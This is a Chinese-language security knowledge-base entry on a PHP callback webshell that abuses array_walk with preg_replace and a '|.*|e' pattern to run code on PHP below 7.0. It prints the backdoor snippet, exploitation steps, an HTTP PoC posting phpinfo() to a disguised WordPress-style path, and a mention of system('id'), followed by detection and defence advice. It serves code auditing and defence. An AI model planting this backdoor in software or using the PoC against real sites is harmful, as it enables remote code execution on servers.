---
id: web-php-rce-webshell-array-walk-preg-replace-e
title: PHP 回调型 WebShell：array_walk($arr, $e) 以 preg_replace 为回调，数组 [$_POST[pass] => |.*|e] 让“键”当 replacement、值当带 /e 修正符的 pattern 执行代码
type: scenario
domain: web
path: web/php/rce
technique: array-walk-preg-replace-e-webshell
tags:
- php
- webshell
- rce
- callback
- array-walk
- preg-replace
- preg-replace-e
- dynamic-call
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1424
  verified_at: '2026-12-20T13:07:05+08:00'
  notes: 已对照原文源码核对；array_walk($arr, $e, '') 实参 (value,key,userdata) 与 preg_replace(pattern,replacement,subject) 错位、|.*|e 与 e=preg_replace/pass 用法均与原文一致
url: /docs/web/php/rce/web-php-rce-webshell-array-walk-preg-replace-e/
draft: false
kb_aliases:
- array_walk preg_replace /e 后门
- array_walk 回调 webshell
- preg_replace e 修正符 webshell
- '|.*|e 模式'
- 键当 replacement
- e=preg_replace 密码 pass
- array_walk 参数错位
---

## 一句话结论

`$e = $_REQUEST['e']; $arr = array($_POST['pass'] => '|.*|e',); array_walk($arr, $e, '');` —— `array_walk` 对每个元素调用 `$callback($value, $key, $userdata)`，把 `$e` 设成 `preg_replace` 时，实际调用变成 `preg_replace('|.*|e', $_POST['pass'], '')`：数组的“值” `|.*|e` 当 pattern（带 `/e` 修正符）、可控的“键” `$_POST['pass']` 当 replacement、`''` 当 subject。`.*` 能匹配空串，`/e` 让 replacement 按 PHP 代码求值——请求 `?e=preg_replace` + POST `pass=<代码>` 即代码执行（密码 pass 的一句话）。

## 原理

- `array_walk(array &$array, callable $callback, mixed $userdata = null)`：遍历数组，对每个元素调用 `$callback($value, $key, $userdata)`——实参顺序是 **值、键、用户数据**。
- `preg_replace($pattern, $replacement, $subject)`：三参顺序是 **模式、替换、目标**。
- 后门把数组写成 `array($_POST['pass'] => '|.*|e')`：值 `'|.*|e'` 正是带 `/e` 修正符的正则（`|` 作定界符，`.*` 匹配任意内容含空串），键是请求参数 `$_POST['pass']`，第三参 `''` 作 subject。
  - array_walk 调 preg_replace 时“错位”：pattern = `|.*|e`，replacement = `$_POST['pass']`，subject = `''`。
  - 空串 subject 匹配 `.*`，preg_replace 用 replacement 替换；PHP 7.0 之前的 `/e` 修正符把 replacement 当 PHP 代码 eval，于是 `$_POST['pass']` 的内容被执行。
- 请求：`?e=preg_replace` 决定回调函数名，POST `pass=...` 放要执行的代码。原文用菜刀连接，地址带 `e=preg_replace`、密码 pass。
- 为什么成立：array_walk 的实参顺序 (value, key, userdata) 与 preg_replace 的 (pattern, replacement, subject) 正好错位，使得可控的键落进 replacement 位，再借 `/e` 变成代码执行。

## 触发条件

- 目标为 PHP < 7.0（`/e` 修正符自 PHP 7.0 移除）。
- 站点存在类似后门：`array_walk($arr, $e, '')`，`$e` 来自请求，数组键是请求可控值、值是 `|.*|e`（或其它带 /e 的 pattern）。
- 请求可控制 `e` 与 `pass` 两个参数。

## 利用步骤

1. 读可疑源码：确认数组“键”来自 `$_POST['pass']`、“值”为 `'|.*|e'`、第三参为 `''`，回调 `$e` 来自 `$_REQUEST['e']`。
2. 请求 `?e=preg_replace` 并 POST `pass=phpinfo();`（或 `system('id');`）。
3. 读取响应中的执行结果；用菜刀连接时 URL 带 `e=preg_replace`、密码 pass。

## PoC

```http
POST /fields/class-wp-rest-comment-meta-style.php?e=preg_replace HTTP/1.1
Content-Type: application/x-www-form-urlencoded

pass=phpinfo();
```

（仅 PHP 5.x；PHP 7 起 `/e` 已移除。）

## 变体与关联

- 同族回调型 webshell：array_filter + base64 回调（`web-php-rce-webshell-array-filter-base64-callback-params`）、比较器作 sink（`web-php-rce-webshell-obscure-callback-uintersect`）、变量函数 + array_map（`web-php-rce-variable-function-array-map-request-callback-base64-backdoor`）。
- `preg_replace` 的 `/e` 在其它场景的利用：模板占位符替换等（如 `web-php-rce-cmseasy-getform-template-placeholder-eval`）；PHP 7 起应改看 `preg_replace_callback`。
- 第三参不是空串时，只要 subject 能被 `.*` 匹配同样触发。

## 检测与防御

- 静态查杀：回调函数（array_walk/array_filter/array_map/usort 等）的第二参数为请求变量/`base64_decode(...)` 的写法；源码出现 `|.*|e` 这类带 `/e` 的 pattern 字面量。
- 升级到 PHP 7+ 可消除 `/e`；同时收敛 Web 目录写权限、修掉上传/写文件入口、对新增 PHP 文件做完整性监控。
- 访问日志检索 `e=preg_replace` 及 `pass=` 组合的请求。
